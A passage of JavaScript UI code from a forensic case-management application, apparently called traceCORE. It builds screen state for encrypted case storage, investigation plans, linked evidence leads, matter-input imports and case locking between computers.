      crKey: s.crKey || '', crPrint: function () { self.crPrint(); }, crSave: function () { self.crSaveKey(); }, crCopy: function () { self.crCopyKey(); },
      crStored: !!s.crStored, crToggleStored: function () { self.setState({ crStored: !s.crStored }); }, crLast6: s.crLast6 || '', crSetLast6: function (e) { self.setState({ crLast6: e.target.value, crErr: '' }); },
      crFinishOff: !crFinOk, crFinishStyle: crFinOk ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;', crFinish: function () { if (crFinOk) { self.crFinishRun(); } },
      crFacts: [{ k: 'Turned on', v: (crSt.Confirmed || crSt.Created || '').slice(0, 16) || '–' }, { k: 'Unlocked with', v: 'The drive passphrase' }, { k: 'Recovery key', v: 'Shown once at setup; traceCORE keeps only its public half' }, { k: 'Large evidence', v: 'Files over ' + crSize(crSt.LazyFrom || 2000000000) + ' stay encrypted at opening until a step needs them' }],
      rcCases: rcSealed, rcCase: s.rcCase || '', rcSetCase: function (e) { self.setState({ rcCase: e.target.value, rcErr: '' }); }, rcKey: s.rcKey || '', rcSetKey: function (e) { self.setState({ rcKey: e.target.value, rcErr: '' }); },
      rcErr: s.rcErr || '', rcOff: !rcOk, rcStyle: rcOk ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;', rcGo: function () { if (rcOk) { self.crRecoverRun(); } }
    };
    if (crK && crK.sealed) { crVals.cmSub = 'Not open · sealed: ' + (crKC.Files || 0) + ' files, ' + crSize(crKC.Bytes) + ', all encrypted'; }
    else if (crKOpen && crKC.State && !cmRo) { crVals.cmSub = 'Open now – new runs and email checks are saved here · encrypted at rest'; }
    // 7.5 H3a: investigation profile (new case form, change dialog) and the plan on the case screen
    var ivData = s.invChoices || INV_SAMPLE, ivPr = (ivData.Profiles || []).filter(function (p) { return p.Id === (s.ivProfile || ''); })[0] || null;
    var ivQText = {}; (ivData.Questions || []).forEach(function (q) { ivQText[q.id] = q.text; });
    var ivChip = function (on) { return 'padding: 7px 13px; border-radius: 999px; font: inherit; font-size: 13px; font-weight: 600; cursor: pointer; ' + (on ? 'border: 1px solid #0a6cdb; background: #0a6cdb; color: #ffffff;' : 'border: 1px solid #c6c6c8; background: #ffffff; color: #1c1c1e;'); };
    var ivQs = ivPr ? ivPr.Questions : [], ivOn = s.ivQs || [];
    var cpP = s.casePlan && crK && s.casePlanFor === crK.id ? s.casePlan : null;
    var cpBadge = { 'IN CASE': '#e5f4e4;#14501c', 'IN MATTER': '#e5f4e4;#14501c', 'CAN COLLECT HERE': '#e8f1fc;#0a6cdb', 'NEEDS ADMIN': '#fff4e0;#7a4b00', 'OTHER COMPUTER': '#ececf0;#636366', 'M365 CASE': '#ececf0;#636366', 'NOT ADDED': '#ececf0;#636366', 'OPT-IN': '#efedff;#4b3aa8', 'HAS RECORDS': '#e5f4e4;#14501c', 'PARTLY': '#fff4e0;#7a4b00', 'NOT YET': '#fbebeb;#a11b12' };
    var cpBs = function (t) { var c = (cpBadge[t] || '#ececf0;#636366').split(';'); return 'font-size: 11px; font-weight: 600; padding: 2px 8px; border-radius: 999px; white-space: nowrap; background: ' + c[0] + '; color: ' + c[1] + ';'; };
    var cpOpenQ = s.cpOpenQ || {};
    var ivVals = {
      ivProfiles: (ivData.Profiles || []).map(function (p) { return { name: p.Name, style: ivChip(s.ivProfile === p.Id), pick: function () { self.setState({ ivProfile: p.Id, ivQs: p.Questions.filter(function (q) { return (p.Off || []).indexOf(q) < 0; }) }); } }; }),
      ivSummary: ivPr ? ivPr.Summary : 'Pick a profile: it chooses the questions and, from the artifact definitions, the sources that answer them.',
      ivQs: ivQs.map(function (q) { var on = ivOn.indexOf(q) >= 0; return { text: ivQText[q] || q, on: on, toggle: function () { var a = (self.state.ivQs || []).slice(), i = a.indexOf(q); if (i >= 0) { a.splice(i, 1); } else { a.push(q); } self.setState({ ivQs: a }); } }; }),
      ivTargets: Object.keys(ivData.Targets || {}).map(function (k) { return { id: k, name: ivData.Targets[k] }; }), ivTarget: s.ivTarget || '', ivSetTarget: function (e) { self.setState({ ivTarget: e.target.value }); },
      ivFrom: s.ivFrom || '', ivSetFrom: function (e) { self.setState({ ivFrom: e.target.value }); }, ivTo: s.ivTo || '', ivSetTo: function (e) { self.setState({ ivTo: e.target.value }); },
      ivBrowser: !!s.ivBrowser, ivToggleBrowser: function () { self.setState({ ivBrowser: !self.state.ivBrowser }); }, ivMsgs: !!s.ivMsgs, ivToggleMsgs: function () { self.setState({ ivMsgs: !self.state.ivMsgs }); },
      pfOn: !!s.pfOpen, pfTitle: s.pfOpen && s.pfOpen.had ? 'Change what ' + s.pfOpen.name + ' investigates' : 'What does ' + (s.pfOpen ? s.pfOpen.name : 'this case') + ' investigate?', pfNeedReason: !!(s.pfOpen && s.pfOpen.had),
      pfReason: s.pfReason || '', pfSetReason: function (e) { self.setState({ pfReason: e.target.value }); }, pfErr: s.pfErr || '', pfCancel: function () { self.setState({ pfOpen: null, pfErr: '' }); }, pfSave: function () { self.pfSave(); },
      cmProfChipOn: !!(crK && crK.raw && crK.raw.Investigation), cmProfChip: crK && crK.raw && crK.raw.Investigation ? String(crK.raw.Investigation.ProfileName || '').toUpperCase() : '',
      cpNoProfileOn: !!(crK && !crK.sealed && cpP && cpP.Set === false), cpChoose: function () { self.pfOpenFor(cmM, crK, cpP); },
      cpOn: !!(crK && !crK.sealed && cpP && cpP.Set), cpHead: cpP && cpP.Set ? 'INVESTIGATION PLAN · ' + String(cpP.ProfileName).toUpperCase() + ' · ' + cpP.Counts.Questions + ' QUESTIONS · ' + cpP.Counts.Has + ' ANSWERED BY RECORDS HERE, ' + cpP.Counts.Partly + ' PARTLY, ' + cpP.Counts.Not + ' NOT YET' : '',
      cpCollect: function () { self.cpCollect(cpP); }, cpChange: function () { self.pfOpenFor(cmM, crK, cpP); },
      cpRows: cpP && cpP.Set ? [].concat(cpP.Questions || []).map(function (q) {
        var src = [].concat(q.Sources || []), open = !!cpOpenQ[q.Id], shown = open ? src : src.slice(0, 6), sel = s.cpSrc && s.cpSrc.q === q.Id ? src.filter(function (x) { return x.Id === s.cpSrc.id; })[0] : null;
        var miss = src.filter(function (x) { return x.State !== 'IN CASE' && x.State !== 'IN MATTER' && x.Note; })[0];
        return { status: q.Status, statusStyle: cpBs(q.Status), text: q.Text,
          sources: shown.map(function (x) { return { name: x.Name, badge: x.State, badgeStyle: cpBs(x.State), pick: function () { self.setState({ cpSrc: sel && sel.Id === x.Id ? null : { q: q.Id, id: x.Id } }); } }; }),
          moreOn: src.length > 6, moreLabel: open ? 'Fewer' : '+' + (src.length - 6) + ' more', more: function () { var o = Object.assign({}, self.state.cpOpenQ || {}); o[q.Id] = !o[q.Id]; self.setState({ cpOpenQ: o }); },
          inspectOn: !!sel, inspectName: sel ? sel.Name + (sel.Kind === 'artifact' ? ' · ' + sel.Id + ' · ' + sel.Validation : '') : '', inspectA: sel ? (sel.Kind === 'artifact' ? 'Shows: ' + sel.Establishes : 'How to add it: ' + sel.How) : '', inspectB: sel ? (sel.Kind === 'artifact' ? 'Limits: ' + sel.Limitations + (sel.Note ? ' · ' + sel.Note : '') : (sel.Note || '')) : '',
          noteOn: !src.length || !!miss || q.Proposed > 0, note: !src.length ? 'No source in the definitions answers this for the case\'s target. Records from elsewhere (statements, matter inputs) may.' : (miss ? miss.Name + ': ' + miss.Note + '. ' : '') + (q.Proposed ? q.Proposed + ' more known locations (proposed definitions, not collected by default): see the Artifact library.' : '') };
      }) : [],
      cpFoot: cpP && cpP.Set ? 'Target: ' + cpP.TargetName + '. IN CASE / IN MATTER = records already here · CAN COLLECT HERE = on this computer · NEEDS ADMIN · OTHER COMPUTER = collect it on that computer · M365 CASE = in a Microsoft 365 case · NOT ADDED = an input to add · OPT-IN = sensitive, not allowed for this case. "In case" means the source was collected, not that it covers the whole period (see Coverage). Click a source for what it shows and its limits. Definitions ' + cpP.Definitions + (cpP.Pinned ? ' (case pinned to ' + cpP.Pinned + ')' : '') + '.' : ''
    };
    // 7.5 H3b-2: Linked leads, Add a matter input, marks and findings from a lead
    var ldD = s.ldData || null, ldL = s.ldLead || null, ldMx = null, ldTypeShort = { ip: 'IP', account: 'Account', msgid: 'Message-ID', ref: 'Payment ref', sha: 'File' };
    CMX.forEach(function (c) { c.matters.forEach(function (m) { if (m.id === s.ldMatter) { ldMx = m; } }); });
    function ldSpan(n) { n = Number(n); if (!(n >= 0)) { return ''; } return n < 1 ? 'within a minute' : n < 120 ? Math.round(n) + ' min' : n < 2880 ? Math.round(n / 60) + ' h' : Math.round(n / 1440) + ' days'; }
    function ldPrec(p) { return p === 'date only' ? 'day only' : p === 'about' ? 'about' : p === 'minute' ? '±1 min' : p === 'hour' ? '±1 h' : '±0 s'; }
    var ldItems = [].concat((ldD && ldD.Leads) || []).map(function (l) { var on = s.ldSel === l.Id;
      return { title: (ldTypeShort[l.Type] || l.TypeName) + ' ' + (l.Type === 'sha' ? String(l.Value).slice(0, 12) + '…' : l.Value), sub: [].concat(l.SourceList || []).map(function (x) { return x.Code; }).join(' · ') + ' · ' + l.Sources + ' sources' + (ldSpan(l.SpanMinutes) ? ', ' + ldSpan(l.SpanMinutes) : ''),
        go: function () { self.ldPick(l.Id); }, style: 'display: block; width: 100%; text-align: left; border: 0; border-top: 1px solid #f0f0f3; background: ' + (on ? '#e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb' : '#ffffff') + '; padding: 10px 16px; font: inherit; color: inherit; cursor: pointer;' }; });
    var ldRecs = ldL ? [].concat(ldL.List || []).map(function (r) { var cb = [].concat(r.ContradictedBy || []), ct = [].concat(r.Contradicts || []), stmt = r.Side === 'Statement';
      return { when: String(r.When || '').slice(5, 19).replace('-', '-'), prec: ldPrec(r.Precision), kind: r.Kind || r.Label, what: [r.Action, r.Account, r.Address].filter(function (x) { return x; }).join(' · ') + (r.Detail ? ' – ' + String(r.Detail).slice(0, 220) : ''), src: r.Source,
        conOn: cb.length > 0 || ct.length > 0, con: cb.length ? 'CONTRADICTED BY ' + cb.map(function (x) { return String(x.When || '').slice(5, 16) + (x.Note ? ' (' + x.Note + ')' : ''); }).join('; ') : (ct.length ? 'CONTRADICTS a record in this lead' : ''),
        style: 'display: grid; grid-template-columns: 112px minmax(0, 1fr); gap: 12px; padding: 9px 16px; border-top: 1px solid #f0f0f3; font-size: 13px; align-items: start; background: ' + (cb.length || ct.length ? '#fdf3e8' : (stmt ? '#eef5ff' : '#ffffff')) + ';' }; }) : [];
    var mkOk = !!s.mkRec && !!s.mkBy && !s.mkBusy, lfOk = !!s.lfCase && !s.lfBusy, miOk = !!s.miFile && !!s.miKind && !s.miBusy && !s.miResult;
    var MI_KINDS = [['SignIn', 'Sign-in log', 'bank, vendor or Microsoft 365 export'], ['Payment', 'Payments and transactions', 'bank confirmations, statements, wire/ACH recall requests, QuickBooks audit log export. Keeps each reference (wire, trace, check number) so leads can link them.'],
      ['EmailOriginal', 'Email originals (.eml, .msg)', 'headers, Message-ID, the servers it passed, attachments\' names, sizes and SHA-256. Attachments are never opened.'], ['DocVersion', 'Document versions', 'Word, Excel and PDF files: author, last saved by, created and modified, revision, the program that made it, SHA-256.'],
      ['Call', 'Phone records', 'carrier call and text logs'], ['Statement', 'Statement', 'what a person wrote or said (checked against the records, never treated as one)'], ['Known', 'Known values', 'IPs, phone numbers, accounts you already know'], ['Document', 'Dated letter or notice', 'facts from an organization\'s email, letter or notice'], ['Event', 'Other dated records', '']];
    var mir = s.miResult && s.miResult.Input;
    var ldVals = {
      ldOn: !!s.ldOn && s.screen === 'cases', ldCrumb: ldMx ? 'MATTER · ' + String(ldMx.name || '').toUpperCase() : 'MATTER', ldBackWord: s.ldBack === 'case' ? 'case' : 'matter',
      ldClose: function () { self.setState({ ldOn: false, ldLead: null, ldSel: '' }); }, ldRefresh: function () { self.ldLoad(); }, ldErr: s.ldErr || '',
      ldNotBuilt: !!ldD && !ldD.Built, ldItems: ldItems, ldNone: !!ldD && !ldItems.length, ldNoneText: s.ldBusy ? 'Finding leads…' : (ldD && !ldD.Built ? 'Build the timeline first.' : 'No value is shared by two or more sources yet.'),
      ldCountText: s.ldBusy && !ldD ? 'FINDING LEADS…' : ldItems.length + ' LEAD' + (ldItems.length === 1 ? '' : 'S') + ' · BY STRENGTH OF LINK',
      ldHasLead: !!ldL, ldNoLead: !ldL, ldHead: ldL ? (ldL.TypeName + ' ' + ldL.Value + ' · ' + String(ldL.First || '').slice(0, 16) + ' – ' + String(ldL.Last || '').slice(0, 16) + ' · matter time zone' + (ldL.Records > ldL.Shown ? ' · first ' + ldL.Shown + ' of ' + ldL.Records + ' records' : '')).toUpperCase() : '',
      ldRecs: ldRecs, ldLimits: ldL ? [].concat(ldL.Limits || []).join(' ') : '',
      ldOpenBtn: function () { self.ldOpen(cmM, cmK ? 'case' : 'matter'); }, ldFindingAsk: function () { self.lfAsk(); }, ldMarkAsk: function () { self.setState({ mkOn: true, mkRec: '', mkBy: '', mkSearch: '', mkFoundList: [], mkNote: '', mkErr: '' }); },
      ldTimeline: function () { self.ldTimeline(); },
      cmShowDetail: !cmEmpty && !cmNewKind && !(s.ldOn && s.screen === 'cases'),
      mkOn: !!s.mkOn, mkRec: s.mkRec || '', mkSetRec: function (e) { self.setState({ mkRec: e.target.value, mkErr: '' }); },
      mkRecOpts: ldL ? [].concat(ldL.List || []).map(function (r) { return { id: r.Id, t: String(r.When || '').slice(0, 16) + ' · ' + (r.Kind || '') + ' · ' + String(r.Action || '').slice(0, 70) }; }) : [],
      mkSearch: s.mkSearch || '', mkSetSearch: function (e) { self.mkFind(e.target.value); },
      mkFound: [].concat(s.mkFoundList || []).map(function (r) { var on = s.mkBy === r.Id; return { t: String(r.When || '').slice(0, 16) + ' · ' + r.Code + ' · ' + (r.Kind || '') + ' · ' + String(r.Action || '').slice(0, 60) + (r.Detail ? ' – ' + String(r.Detail).slice(0, 60) : ''), go: function () { self.setState({ mkBy: r.Id, mkErr: '' }); },
        style: 'display: block; width: 100%; text-align: left; border: 0; border-top: 1px solid #f0f0f3; padding: 8px 12px; font: inherit; font-size: 13px; cursor: pointer; background: ' + (on ? '#e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb' : '#ffffff') + ';' }; }),
      mkNone: ![].concat(s.mkFoundList || []).length, mkNote: s.mkNote || '', mkSetNote: function (e) { self.setState({ mkNote: e.target.value }); }, mkErr: s.mkErr || '',
      mkOff: !mkOk, mkStyle: mkOk ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;', mkGo: function () { if (mkOk) { self.mkRun(); } }, mkCancel: function () { self.setState({ mkOn: false }); },
      lfOn: !!s.lfOn, lfCase: s.lfCase || '', lfSetCase: function (e) { self.setState({ lfCase: e.target.value, lfErr: '' }); }, lfCases: ldMx ? ldMx.cases.filter(function (k) { return !k.sealed; }).map(function (k) { return { id: k.caseId, name: k.name }; }) : [],
      lfText: s.lfText || '', lfSetText: function (e) { self.setState({ lfText: e.target.value }); }, lfErr: s.lfErr || '', lfOff: !lfOk, lfStyle: lfOk ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;',
      lfGo: function () { if (lfOk) { self.lfRun(); } }, lfCancel: function () { self.setState({ lfOn: false }); },
      miOn: !!s.miOn, miCrumb: s.miMatter ? 'MATTER · ' + String(s.miMatter.name || '').toUpperCase() : '',
      miKinds: MI_KINDS.map(function (k) { var on = s.miKind === k[0]; return { on: on ? 'true' : 'false', name: k[1], help: k[2] || 'any other file with dates', go: function () { if (!s.miResult) { self.setState({ miKind: k[0], miErr: '' }); } },
        style: 'display: flex; gap: 10px; align-items: flex-start; width: 100%; text-align: left; border: 0; border-top: 1px solid #f0f0f3; padding: 10px 12px; font: inherit; font-size: 13px; line-height: 18px; cursor: pointer; background: ' + (on ? '#e8f1fc' : '#ffffff') + ';',
        dot: 'flex: none; width: 16px; height: 16px; margin-top: 1px; border-radius: 50%; box-sizing: border-box; border: ' + (on ? '5px solid #0a6cdb' : '1.5px solid #8e8e93') + ';' }; }),
      miFile: s.miFile || 'No file chosen', miPick: function () { self.miPick(); }, miBy: s.miBy || '', miSetBy: function (e) { self.setState({ miBy: e.target.value }); }, miWhen: s.miWhen || '', miSetWhen: function (e) { self.setState({ miWhen: e.target.value }); },
      miZoneOn: s.miKind !== 'EmailOriginal' && s.miKind !== 'DocVersion' && s.miKind !== 'Known', miZone: s.miZone || 'Case', miSetZone: function (e) { self.setState({ miZone: e.target.value }); },
      miFoundOn: !!mir, miFoundHead: mir ? 'Added ' + mir.Code + '.' : '', miFound: mir ? (mir.Found || 'Copied and fingerprinted; read it in Case timeline (its columns and time zone).') : '',
      miNotes: mir ? [].concat(mir.Notes || []).map(function (t) { return { t: t }; }) : [], miErr: s.miErr || '',
      miAddOn: !mir, miAddOff: !miOk, miAddStyle: miOk ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;', miAddLabel: s.miBusy ? 'Copying and reading…' : 'Add to the matter', miAdd: function () { if (miOk) { self.miRun(); } },
      miCancelLabel: mir ? 'Done' : 'Cancel', miCancel: function () { if (!s.miBusy) { self.setState({ miOn: false, miResult: null }); } }
    };
    var lkVals = {
      lkOn: !!lkP && lkP.Kind !== 'unlock', lkIsOther: lkOther, lkComputer: lkP ? lkP.Computer : '',
      lkTitle: lkOther ? 'This case is open on another computer' : 'Open in another traceCORE window',
      lkText: !lkP ? '' : (lkOther ? 'traceCORE on ' + lkP.Computer + ' opened it and has not closed it. Either it is still open there, or the drive was removed without closing the case.' : 'This case is already open in another traceCORE window on this computer (since ' + String(lkP.Opened || '').slice(11, 16) + '). Only one window can change a case. Switch to that window, or open it here read-only.'),
      lkFacts: lkP ? [{ k: 'Computer ' + String.fromCharCode(183) + ' user', v: lkP.Computer + ' ' + String.fromCharCode(183) + ' ' + lkWho(lkP.User) }, { k: 'Opened', v: (lkP.Opened || '?') + ' (its clock)' }, { k: 'Last sign of life', v: String(lkP.Heartbeat || '?').slice(11, 16) + ' (its clock; it updates this every minute while open)' }] : [],
      lkReason: s.lkReason || '', lkSetReason: function (e) { self.setState({ lkReason: e.target.value }); },
      lkTakeOff: !String(s.lkReason || '').trim(), lkTakeStyle: String(s.lkReason || '').trim() ? 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 1px solid #c6c6c8; background: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 1px solid #c6c6c8; background: #ffffff; font-weight: 600; opacity: 0.4;',
      lkCancel: function () { self.lkCancel(); }, lkRead: function () { self.lkOpen('readonly'); }, lkTake: function () { if (String(self.state.lkReason || '').trim()) { self.lkOpen('takeover'); } },
      cmRoOn: cmRo, cmRoCanTake: cmRo && !!cmLb.Computer && cmLb.State === 'OtherComputer',
      cmRoText: cmRo ? (cmLb.State === 'OtherWindow' ? 'This case is open in another traceCORE window on this computer since ' + String(cmLb.Opened || '').slice(11, 16) + '. You can look, search, export and print; runs, imports, findings and edits are off until it is closed there.' : (cmLb.Computer ? 'This case is open on ' + cmLb.Computer + (cmLb.User ? ' (' + lkWho(cmLb.User) + ')' : '') + ' since ' + String(cmLb.Opened || '').slice(0, 16) + '. ' : 'Opened read-only. ') + 'You can look, search, export and print; runs, imports, findings and edits are off until it is closed there or you take over.') : '',
      cmRoTake: function () { self.setState({ lkPrompt: { Matter: cmM ? cmM.id : '', Case: cmK ? cmK.caseId : '', Name: cmK ? cmK.name : '', State: 'OtherComputer', Computer: cmLb.Computer, User: cmLb.User, Opened: cmLb.Opened, Heartbeat: cmLb.Heartbeat }, lkReason: '' }); },
      cmWriteS: cmRo ? 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 1px solid #c6c6c8; background: #ffffff; font-weight: 600; opacity: 0.4;' : 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 1px solid #c6c6c8; background: #ffffff; font-weight: 600;', cmWriteP: cmRo ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;', cmOpenStyle: cmRo ? 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 1px solid #c6c6c8; background: #ffffff; font-weight: 600; opacity: 0.4;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;',
      cmChkOn: !!cmSC, cmChkShow: !!s.cmChkShow, cmChkToggle: function () { self.setState({ cmChkShow: !self.state.cmChkShow }); }, cmChkToggleLabel: s.cmChkShow ? 'Hide details' : 'Details', cmChkDismiss: function () { self.cmChkDismiss(); },
      cmChkBand: 'flex: none; display: flex; flex-wrap: wrap; align-items: center; gap: 12px; padding: 12px 16px; border-radius: 14px; font-size: 13px; line-height: 18px; ' + (cmSCProb ? 'background: #fbebeb; color: #7a1d15;' : (cmSCWarn ? 'background: #fff4e0; color: #6b4200;' : 'background: #e5f4e4; color: #14501c;')),
      cmChkHead: cmSCOther ? 'Checked after the case was left open' : 'Checked after traceCORE ended',
      cmChkTitle: cmSC ? 'CHECK ' + String.fromCharCode(183) + ' ' + String((cmSC.Check || {}).When || '').slice(0, 16) + ' ON ' + String((cmSC.Check || {}).Computer || '').toUpperCase() : '',
      cmChkText: !cmSC ? '' : (cmSCOther ? 'on ' + cmSCFrom.Computer + ' (' + String(cmSCFrom.Opened || '').slice(0, 16) + '). ' : 'without closing the case. ') + (cmSCProb ? cmSCProb + ' problem' + (cmSCProb === 1 ? ' needs' : 's need') + ' a look.' : 'Nothing is damaged' + (cmSCFixed ? '; ' + cmSCFixed + ' thing' + (cmSCFixed === 1 ? ' was' : 's were') + ' put right' : '') + (cmSCWarn ? '; ' + cmSCWarn + ' step' + (cmSCWarn === 1 ? '' : 's') + ' did not finish' : '') + '.'),
      cmChkItems: cmSCItems.map(function (i) { var bad = i.Kind === 'problem', w = i.Kind === 'warn'; return { text: i.Text, mark: bad || w ? '!' : String.fromCharCode(10003), dot: 'flex: none; width: 20px; height: 20px; margin-top: 1px; border-radius: 50%; color: #ffffff; font-size: 12px; font-weight: 700; text-align: center; line-height: 20px; background: ' + (bad ? '#c4281c' : (w ? '#c98a00' : '#1d8a2e')) + ';' }; })
    };
    var cmVals = {
      isCases: s.screen === 'cases', cmTree: cmTree, cmEmpty: cmEmpty && !cmNewKind, cmShowDetail: !cmEmpty && !cmNewKind,
      cmIsClient: !cmNewKind && cmSelKind === 'c' && !!cmC, cmIsMatter: !cmNewKind && cmSelKind === 'm', cmIsCase: !cmNewKind && cmSelKind === 'k',
      cmIsUnassigned: !cmNewKind && cmSelKind === 'm' && !!cmC && cmC.id === '_none',
      cmCrumb: !cmC ? '' : cmSelKind === 'c' ? 'CLIENT' : cmSelKind === 'm' ? 'MATTER · ' + cmC.name.toUpperCase() : 'CASE · ' + cmC.name.toUpperCase() + ' › ' + cmM.name.toUpperCase(),
      cmTitle: cmK ? cmK.name : cmM ? cmM.name : cmC ? cmC.name : '',
      cmSub: cmK ? (cmK.id === s.cmOpen ? (cmRo ? 'Open read-only – runs are not saved here' : 'Open now – new runs and email checks are saved here') : 'Not open') : cmM ? (cmM.period || 'No period set') + (cmM.tz ? ' · ' + cmM.tz : '') + ' · ' + cmM.inputs.length + ' matter inputs · ' + cmM.cases.length + ' cases' : cmC ? cmC.matters.length + ' matter(s)' : '',
      cmProfile: cmC ? cmC.profile.map(function (p) { return { k: p[0], v: p[1] }; }) : [],
      cmInputs: cmM ? cmM.inputs.map(function (i) { return { id: i[0], name: i[1], size: i[2], when: i[3], sha: i[4] }; }) : [], cmNoInputs: !!cmM && cmM.inputs.length === 0,
      cmMatterCases: cmM ? cmM.cases.map(function (k) { return { name: k.name, sub: k.who + ' · ' + k.runs.length + ' run(s)', on: self.cmInOf(k), toggle: function () { self.cmToggleIn(cmM, k); }, open: function () { self.setState({ cmSel: 'k:' + k.id }); } }; }) : [],
      cmNoCases: !!cmM && cmM.cases.length === 0,
      cmMatterTlLabel: 'Matter timeline · ' + nIn + ' case' + (nIn === 1 ? '' : 's'),
      cmMatterTimeline: function () { self.cmMatterTimeline(cmM); },
      cmImport: function () { if (cmM) { self.cmImport(cmM); } },
      cmCaseWho: cmK ? cmK.who : '', cmCasePeriod: cmM ? (cmM.period || 'No period set') + (cmM.tz ? ' · ' + cmM.tz : '') : '', cmCaseVersions: cmK ? cmK.versions : '',
      cmCaseUses: cmK && cmM ? cmM.inputs.map(function (i) { var on = self.cmUsesOf(cmK).indexOf(i[0]) >= 0; return { id: i[0], name: i[1], on: on, toggle: function () { self.cmToggleUse(cmM, cmK, i[0]); } }; }) : [],
      cmCaseNoUses: !!cmK && (!cmM.inputs.length || self.cmUsesOf(cmK).length === 0),
      cmCaseRuns: cmK ? cmK.runs.map(function (r) { var pk = r[4] || null, tr = !pk && /^Incident trace/.test(r[0]); return { what: r[0], when: r[1], state: r[2], sub: r[5] || '', hasSub: !!r[5], stateStyle: pk ? 'color: #1d6b27; font-weight: 600; font-size: 13px; line-height: 18px;' : 'overflow: hidden; text-overflow: ellipsis; white-space: nowrap; color: #636366;', open: function () { self.cmOpenRun(r); }, hasAct: !!pk || tr, actLabel: pk ? 'Verify again' : 'Export as package…', act: function () { if (pk) { self.exVerifyPath(r[3]); } else { self.exExportOpen(r, cmK); } } }; }) : [], cmCaseNoRuns: !!cmK && !cmK.runs.length, cmAddPkg: function () { self.exAddPick(cmK); },
      cmOpenLabel: cmK && cmK.id === s.cmOpen ? (cmRo ? 'Read-only' : 'Open now') : 'Open this case', cmOpenCase: function () { if (cmK && cmK.id !== s.cmOpen) { self.cmOpenCase(cmM, cmK); } },
      cmLegacy: cmK ? self.cmLegacy().map(function (l) { return { name: l.Name, when: l.When, link: function () { self.cmLink(cmM, cmK, l.Path); } }; }) : [],
      cmHasLegacy: !!cmK && self.cmLegacy().length > 0,
      cmAssignOptions: CMX.filter(function (c) { return c.id !== '_none'; }).map(function (c) { return { id: c.id, name: c.name }; }),
      cmAssignPick: s.cmAssignTo || '', cmSetAssign: set('cmAssignTo'), cmAssign: function () { if (cmM) { self.cmAssign(cmM, s.cmAssignTo || ''); } },
      // New client / matter / case
      cmNew: function () { self.setState({ cmNew: 'choose' }); }, cmNewChoose: cmNewKind === 'choose', cmNewClient: cmNewKind === 'client', cmNewMatter: cmNewKind === 'matter', cmNewCase: cmNewKind === 'case',
      cmNewCancel: function () { self.setState({ cmNew: '', cmErr: '', cmReason: '' }); }, cmErr: s.cmErr || '',
      cmPickNewClient: function () { self.setState({ cmNew: 'client', cmErr: '' }); },
      cmPickNewMatter: function () { if (!CMX.filter(function (c) { return c.id !== '_none'; }).length) { self.setState({ cmErr: 'Add a client first.' }); return; } self.setState({ cmNew: 'matter', cmErr: '', mnClient: (cmC && cmC.id !== '_none' ? cmC.id : CMX.filter(function (c) { return c.id !== '_none'; })[0].id) }); },
      cmPickNewCase: function () { var ms = []; CMX.forEach(function (c) { c.matters.forEach(function (m) { ms.push(m); }); }); if (!ms.length) { self.setState({ cmErr: 'Add a matter first.' }); return; } self.setState({ cmNew: 'case', cmErr: '', knMatter: cmM ? cmM.id : ms[0].id, knComputer: s.knComputer || self.cmThisComputer() }); },
      cmNewHint: cmM ? 'New case goes into ' + cmM.name + '.' : (cmC ? 'New matter goes under ' + cmC.name + '.' : ''),
      cnName: s.cnName || '', cnSet: set('cnName'), cnOffice: s.cnOffice || '', cnSetOffice: set('cnOffice'), cnHome: s.cnHome || '', cnSetHome: set('cnHome'), cnBanks: s.cnBanks || '', cnSetBanks: set('cnBanks'),
      cnBankDomains: s.cnBankDomains || '', cnSetBankDomains: set('cnBankDomains'), cnVendors: s.cnVendors || '', cnSetVendors: set('cnVendors'), cnVendorDomains: s.cnVendorDomains || '', cnSetVendorDomains: set('cnVendorDomains'),
      cnApprovers: s.cnApprovers || '', cnSetApprovers: set('cnApprovers'), cnMail: s.cnMail || '', cnSetMail: set('cnMail'),
      mnClientOptions: CMX.filter(function (c) { return c.id !== '_none'; }).map(function (c) { return { id: c.id, name: c.name }; }), mnClient: s.mnClient || '', mnSetClient: set('mnClient'),
      mnName: s.mnName || '', mnSetName: set('mnName'), mnFrom: s.mnFrom || '', mnSetFrom: set('mnFrom'), mnTo: s.mnTo || '', mnSetTo: set('mnTo'),
      knMatterOptions: (function () { var o = []; CMX.forEach(function (c) { c.matters.forEach(function (m) { o.push({ id: m.id, name: c.name + ' › ' + m.name }); }); }); return o; })(), knMatter: s.knMatter || '', knSetMatter: set('knMatter'),
      knName: s.knName || '', knSetName: set('knName'), knKind: s.knKind || 'Computer', knSetKind: set('knKind'), knComputer: s.knComputer || '', knSetComputer: set('knComputer'),
      knUser: s.knUser || '', knSetUser: set('knUser'),
